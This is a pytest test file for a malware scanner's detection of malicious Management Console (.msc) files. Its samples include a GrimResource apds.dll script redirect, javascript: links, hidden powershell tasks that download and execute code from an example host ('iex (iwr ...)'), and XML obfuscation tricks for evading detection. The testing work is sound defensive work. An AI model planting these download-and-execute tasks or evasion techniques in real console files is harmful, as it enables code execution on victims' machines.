"""Management Console (.msc) files that run code when opened. Harmless samples: the script only
calls alert() and the commands name example hosts; nothing is opened."""
import pytest

from zscan import msc
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False))


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def found(rep):
    return [(f.title, f.severity) for f in rep.findings if f.source == "msc"]


CONSOLE = """<?xml version="1.0"?>
<MMC_ConsoleFile ConsoleVersion="3.0" ProgramMode="UserSDI">
  <ConsoleFileID>a7bdb7c9-1e0c-4c2b-8b0a-000000000000</ConsoleFileID>
  <Views><View ID="1" ScopePaneWidth="25"/></Views>
  %s
  <StringTables><StringTable><GUID>{71E5B33E-1064-11D2-808F-0000F875A9CE}</GUID><Strings>
    <String ID="1" Refs="1">Favorites</String>
    <String ID="8" Refs="2">%s</String>
  </Strings></StringTable></StringTables>
</MMC_ConsoleFile>
"""


def console(task="", string="Computer Management (Local)"):
    return (CONSOLE % (task, string)).encode()


def task(command, params):
    return (f'<Tasks><Task Type="CommandLine" Command="{command}"><String Name="Name" ID="9"/>'
            f'<CommandLine Directory="" WindowState="Minimized" Params="{params}"/></Task></Tasks>')


def test_grimresource_is_high(scanner, tmp_path):
    s = "res://apds.dll/redirect.html?target=javascript:eval(&quot;alert(1)&quot;)"
    rep = scan(scanner, tmp_path, "Report.pdf.msc", console(string=s))
    assert found(rep) == [("Console file uses the apds.dll redirect to run script (GrimResource)", 4)]
    assert rep.verdict != "clean"


def test_javascript_string_is_high(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "a.msc", console(string="javascript:alert(1)"))
    assert found(rep) == [("Console file carries a javascript: link", 4)]


def test_task_with_risky_powershell_is_high(scanner, tmp_path):
    t = task("powershell.exe", "-w hidden -c iex (iwr https://files.example.net/a.txt)")
    rep = scan(scanner, tmp_path, "Invoice.msc", console(task=t))
    assert found(rep) == [("Console file has a task that starts powershell with a risky command line", 4)]


def test_task_with_inner_command(scanner, tmp_path):
    t = ('<Tasks><Task Type="CommandLine"><CommandLine Directory="" Params="/c dir">'
         '<![CDATA[C:\\Windows\\System32\\cmd.exe]]></CommandLine></Task></Tasks>')
    assert msc.tasks(t) == [("C:\\Windows\\System32\\cmd.exe", "/c dir")]
    rep = scan(scanner, tmp_path, "tools.msc", console(task=t))
    assert found(rep) == [("Console file has a task that starts cmd", 3)]


def test_task_written_in_other_ways(scanner, tmp_path):
    """As the console reads the file: XML can be written in many ways."""
    t = ("<Tasks><x:Task Command='power&#115;hell.exe'\n Type='CommandLine'><!-- </Task> --><String Name='Name'/>"
         "<CommandLine Params='-w hidden -c \"iex (iwr https://files.example.net/a.txt) > x\"'/></x:Task>"
         "<Task Type='CommandLine'><CommandLine Params='/c dir'><![CDATA[cmd]]>.exe</CommandLine></Task>"
         "<!-- <Task Type='CommandLine' Command='cmd.exe'><CommandLine/></Task> --></Tasks>")
    assert msc.tasks(t) == [("powershell.exe", '-w hidden -c "iex (iwr https://files.example.net/a.txt) > x"'),
                            ("cmd.exe", "/c dir")]
    assert msc.tasks('<Task Type="Other" Command="cmd.exe"><CommandLine/></Task><CommandLine Command="cmd.exe"/>') == []


def test_console_behind_a_long_comment(scanner, tmp_path):
    data = console(string="javascript:alert(1)").replace(b"<MMC_", b"<!-- " + b"x" * 10000 + b" --><MMC_", 1)
    assert [s for _, s in found(scan(scanner, tmp_path, "a.msc", data))] == [4]


def test_a_very_long_number_in_a_console(scanner, tmp_path):
    """Python refuses to read it."""
    s = "&#" + "0" * 5000 + "106;avascript:alert(1)"
    assert found(scan(scanner, tmp_path, "a.msc", console(string=s))) == [("Console file carries a javascript: link", 4)]


def test_utf16_console(scanner, tmp_path):
    t = task("cmd.exe", "/c start /min powershell -enc AAAA")
    data = b"\xff\xfe" + (CONSOLE % (t, "x")).encode("utf-16-le")
    assert [s for _, s in found(scan(scanner, tmp_path, "u.msc", data))] == [4]


def test_ordinary_console_is_info(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "compmgmt.msc", console())
    assert found(rep) == [("Microsoft Management Console file", 1)]
    assert rep.verdict == "clean"


def test_other_xml_is_ignored(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "page.xml", b'<?xml version="1.0"?><a href="javascript:void(0)">x</a>')
    assert found(rep) == []
